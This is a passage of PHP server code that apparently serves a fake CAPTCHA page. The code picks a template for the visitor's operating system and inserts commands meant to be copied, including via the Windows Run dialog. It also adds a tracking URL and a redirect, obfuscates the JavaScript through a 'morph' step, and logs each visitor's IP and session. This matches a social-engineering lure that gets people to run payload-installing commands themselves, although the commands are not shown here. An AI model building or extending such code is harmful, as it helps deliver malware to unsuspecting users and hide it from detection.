], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);

// ─── LOAD TEMPLATE ───────────────────────────────────────────────────────────
// Per-OS override: template_id_windows / _macos / _linux → fallback → template_id (general)
$osOverrideCol = match($os) {
    'windows' => 'template_id_windows',
    'macos'   => 'template_id_macos',
    'linux'   => 'template_id_linux',
    default   => null,
};
// Use cached fileRow — no extra SELECT needed
$fileTplData = $fileRow ?: null;
$effectiveTplId = null;
if ($fileTplData) {
    if ($osOverrideCol && !empty($fileTplData[$osOverrideCol])) {
        $effectiveTplId = (int)$fileTplData[$osOverrideCol];
    } elseif (!empty($fileTplData['template_id'])) {
        $effectiveTplId = (int)$fileTplData['template_id'];
    }
}

$tplRow = null;
try {
    if ($effectiveTplId) {
        $tplStmt = $pdo->prepare("SELECT content, name FROM templates WHERE id = ? LIMIT 1");
        $tplStmt->execute([$effectiveTplId]);
        $tplRow = $tplStmt->fetch(PDO::FETCH_ASSOC) ?: null;
    }
    if (!$tplRow) {
        $tplRow = $pdo->query("SELECT content, name FROM templates ORDER BY id ASC LIMIT 1")->fetch(PDO::FETCH_ASSOC) ?: null;
    }
} catch (Throwable $e) {
    cfmd_log('api', 'template load failed', $e);
    $tplRow = null;
}

$templateContent = null;
if ($tplRow) {
    $templateContent = template_disk_content((string)($tplRow['name'] ?? ''))
        ?: ($tplRow['content'] ?? null);
}

if (!$templateContent) {
    $templateContent = file_get_contents(dirname(__DIR__) . '/templates/default.js');
}

$tplName = (string)($tplRow['name'] ?? '');
if ($tplName !== '') {
    $platformCmds['winr'] = function_exists('template_uses_winr') && template_uses_winr($tplName);
    $platformCmds['wine'] = function_exists('template_uses_wine') && template_uses_wine($tplName);
    $commandsJson = json_encode([
        'windows' => $commandToCopy,
        'macos'   => $commandMac,
        'linux'   => $commandLinux,
        'winr'    => !empty($platformCmds['winr']),
        'wine'    => !empty($platformCmds['wine']),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
}

// Подставляем плейсхолдеры
$trackUrl = ($front !== '' && function_exists('chain_front_qs'))
    ? chain_front_qs($front, ['track' => 1])
    : build_api_url($protocol, $host, $token, $fileStreamPath, ['track' => 1]);
// Use cached fileRow — no extra SELECT needed
$themeRaw = (string)($fileRow['template_theme'] ?? '');
$theme = resolve_template_theme($themeRaw, (string)($tplRow['name'] ?? ''));
$templateContent = str_replace(
    [
        '{{COMMAND}}',
        '{{COMMAND_MAC}}',
        '{{COMMAND_LINUX}}',
        '{{COMMANDS_JSON}}',
        '{{TOKEN}}',
        '{{TRACK_URL}}',
    ],
    [
        json_encode($commandToCopy),
        json_encode($commandMac),
        json_encode($commandLinux),
        $commandsJson,
        $token,
        $trackUrl,
    ],
    $templateContent
);
$templateContent = apply_template_theme_placeholders($templateContent, $theme);
$templateContent = patch_legacy_captcha_js($templateContent);
$templateContent .= "\n" . build_template_style_injector($theme);

// Use cached fileRow — no extra SELECT needed
$successRedirect = sanitize_success_redirect_url((string)($fileRow['success_redirect_url'] ?? ''));
$successRedirectJson = json_encode($successRedirect, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);

$runtimePath = dirname(__DIR__) . '/templates/captcha-runtime.js';
if (is_file($runtimePath)) {
    $runtime = file_get_contents($runtimePath);
    if ($runtime !== false) {
        $runtime = str_replace(
            ['{{TOKEN}}', '{{TRACK_URL}}', '{{COMMANDS_JSON}}', '{{SUCCESS_REDIRECT}}'],
            [$token, $trackUrl, $commandsJson, $successRedirectJson],
            $runtime
        );
        $templateContent = $runtime . "\n" . $templateContent;
    }
}


$jsKey = hash('sha256', implode('|', [
    'body3',
    (string)$token,
    (string)$os,
    (string)$tplName,
    (string)$themeRaw,
    (string)$trackUrl,
    (string)$successRedirectJson,
]));
$jsHit = function_exists('js_morph_cache_get') ? js_morph_cache_get($jsKey) : '';
if ($jsHit !== '') {
    $templateContent = $jsHit;
} else {
    if (function_exists('js_morph_bundle') && empty($GLOBALS['__CFMD_PREVIEW__'])) {
        $templateContent = js_morph_bundle($templateContent);
    }
    if (function_exists('js_morph_cache_set')) {
        js_morph_cache_set($jsKey, $templateContent);
    }
}
echo $templateContent;
if (function_exists('cfmd_flush_response')) {
    cfmd_flush_response();
}
if (function_exists('captcha_record_js_view')) {
    captcha_record_js_view($pdo, $token, $clientIp, $sessionId, $os);
}
